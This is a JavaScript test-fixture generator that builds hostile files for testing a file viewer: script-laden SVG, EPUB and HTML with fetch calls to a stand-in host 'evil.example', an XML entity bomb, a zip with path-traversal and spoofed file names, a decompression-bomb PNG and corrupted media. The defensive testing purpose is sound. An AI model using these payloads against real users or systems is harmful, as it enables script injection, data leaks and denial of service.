// Files made to do harm: that run something, load something from outside, take all the memory
// or time there is, or are damaged. server/web/app/test/_hard.mjs opens them in a browser,
// apple/see.sh and SeeTest in the apps.
//
//   node ci/view/hard.mjs DIR [http://address the files want to talk to]
import crypto from 'node:crypto';
import fs from 'node:fs';
import path from 'node:path';
import zlib from 'node:zlib';
import { fileURLToPath } from 'node:url';

const root = fileURLToPath(new URL('../..', import.meta.url));
const crcs = Array.from({ length: 256 }, (_, n) => { let c = n; for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1; return c >>> 0; });
const crc = b => { let c = 0xffffffff; for (const x of b) c = crcs[(c ^ x) & 255] ^ (c >>> 8); return (c ^ 0xffffffff) >>> 0; };
const be = n => { const b = Buffer.alloc(4); b.writeUInt32BE(n >>> 0); return b; };
// zip makes one without any packing
function zip(files) {
  const out = [], dir = []; let off = 0;
  for (const [name, data] of Object.entries(files)) {
    const n = Buffer.from(name), d = Buffer.from(data), h = Buffer.alloc(26); h.writeUInt16LE(20, 0); h.writeUInt16LE(0x800, 2); h.writeUInt32LE(crc(d), 10); h.writeUInt32LE(d.length, 14); h.writeUInt32LE(d.length, 18); h.writeUInt16LE(n.length, 22);
    out.push(Buffer.from('PK\x03\x04'), h, n, d);
    const c = Buffer.alloc(42); c.writeUInt16LE(20, 0); h.copy(c, 2, 0, 26); c.writeUInt32LE(off, 38); dir.push(Buffer.from('PK\x01\x02'), c, n); off += 30 + n.length + d.length;
  }
  const d = Buffer.concat(dir), e = Buffer.alloc(22), k = Object.keys(files).length; e.write('PK\x05\x06', 0, 'latin1'); e.writeUInt16LE(k, 8); e.writeUInt16LE(k, 10); e.writeUInt32LE(d.length, 12); e.writeUInt32LE(off, 16);
  return Buffer.concat([...out, d, e]);
}
export function hard(dir, EVIL = 'http://evil.example') {
  fs.mkdirSync(dir, { recursive: true });
  const put = (n, b) => fs.writeFileSync(path.join(dir, n), b);
  const RUN = `<script>document.title='ran';fetch('${EVIL}/script')</script>`;
  put('script.svg', `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="300" height="200" onload="document.title='ran';fetch('${EVIL}/onload')"><style>@import url(${EVIL}/style.css);</style><rect width="300" height="200" fill="teal"/>${RUN}<image xlink:href="${EVIL}/picture.png" width="50" height="50"/><foreignObject width="100" height="100"><iframe xmlns="http://www.w3.org/1999/xhtml" src="${EVIL}/frame"/></foreignObject></svg>`);
  put('nest.svg', `<?xml version="1.0"?><!DOCTYPE svg [${Array.from({ length: 12 }, (_, i) => `<!ENTITY a${i + 1} "${`&a${i};`.repeat(10)}">`).join('')}<!ENTITY a0 "aaaaaaaaaa">]><svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><text>&a12;</text></svg>`);
  put('outside.epub', zip({ mimetype: 'application/epub+zip', 'META-INF/container.xml': '<container><rootfiles><rootfile full-path="a/book.opf"/></rootfiles></container>', 'a/book.opf': '<package><metadata><title>A Book</title></metadata><manifest><item id="c" href="c.xhtml"/></manifest><spine><itemref idref="c"/></spine></package>',
    'a/c.xhtml': `<html><head><link rel="stylesheet" href="${EVIL}/a.css"/>${RUN}</head><body onload="document.title='ran'"><h1>The only chapter</h1><p>Words <a href="javascript:document.title='ran'">of it</a><a href="https://example.com/">a page</a></p><img src="${EVIL}/pixel.png"/><img src="//evil.example/pixel.png"/><img src="../../../../etc/passwd" onerror="document.title='ran'"/><iframe src="${EVIL}/f"></iframe><svg onload="document.title='ran'"><image href="${EVIL}/i.png"/></svg><video src="${EVIL}/v.mp4"></video></body></html>` }));
  put('page.html', `<body onload="document.title='ran'">${RUN}<img src=x onerror="document.title='ran'">`);
  put('names.zip', zip({ '../../../etc/passwd': 'x', '<img src=x onerror=document.title="ran">.txt': 'x', 'a\u202egpj.exe': 'x', ['long/'.repeat(300) + 'end.txt']: 'x' }));
  put('read me.md', `# Hello <img src=x onerror=alert(1)>\n\n[click](javascript:document.title='ran') ![p](${EVIL}/p.png) <script>document.title='ran'</script>\n\n` + '[' .repeat(200000) + '\n\n' + '**a '.repeat(50000) + '\n\n' + '#'.repeat(6) + ' ' + '#'.repeat(100000) + 'x\n\n' + '`'.repeat(100001) + '\n\nThe end of it');
  put('wide.csv', ','.repeat(400000) + '\n' + 'a,b\n'.repeat(3000));
  put('signs.srt', '');
  // sixty thousand pixels each way, all white: 450 MB of them in a file of half a megabyte
  { const z = zlib.deflateSync(Buffer.alloc(60000 * 7501), { level: 9 }), box = (k, b) => { const d = Buffer.concat([Buffer.from(k), b]); return Buffer.concat([be(b.length), d, be(crc(d))]); }; put('60000.png', Buffer.concat([Buffer.from('\x89PNG\r\n\x1a\n', 'latin1'), box('IHDR', Buffer.concat([be(60000), be(60000), Buffer.from([1, 0, 0, 0, 0])])), box('IDAT', z), box('IEND', Buffer.alloc(0))])); }
  { const j = fs.readFileSync(path.join(root, 'internal/picture/testdata/exif-1.jpg')), i = j.indexOf(Buffer.from([0xff, 0xc0])); const b = Buffer.from(j); b.writeUInt16BE(60000, i + 5); b.writeUInt16BE(60000, i + 7); put('60000.jpg', b); }
  const film = fs.readFileSync(path.join(root, 'internal/media/testdata/film.mkv')), mp4 = fs.readFileSync(path.join(root, 'internal/media/testdata/h264-aac.mp4'));
  const hurt = (b, from, to) => { const c = Buffer.from(b); for (let i = from; i < to; i += 7) c[i] = (c[i] * 31 + i) & 255; return c; };
  put('hurt.mkv', hurt(film, 200000, 400000)); put('cut.mkv', film.subarray(0, film.length >> 1)); put('hurt.mp4', hurt(mp4, 20000, 60000)); put('hurt front.mp4', hurt(mp4, 40, 2000)); put('zeros.mp4', Buffer.alloc(200000)); put('zeros.mkv', Buffer.alloc(200000)); put('text.mp4', '<script>document.title="ran"</script>'.repeat(100));
  for (const n of ['a.docx', 'b.xlsx', 'c.pptx', 'd.odt', 'e.7z', 'f.rar', 'g.tar.gz', 'h.ttf', 'i.stl', 'j.pdf', 'k.heic', 'l.flac', 'm.epub', 'n.3mf']) put('noise ' + n, crypto.randomBytes(5000));
}
if (process.argv[1] === fileURLToPath(import.meta.url)) hard(process.argv[2], process.argv[3]);
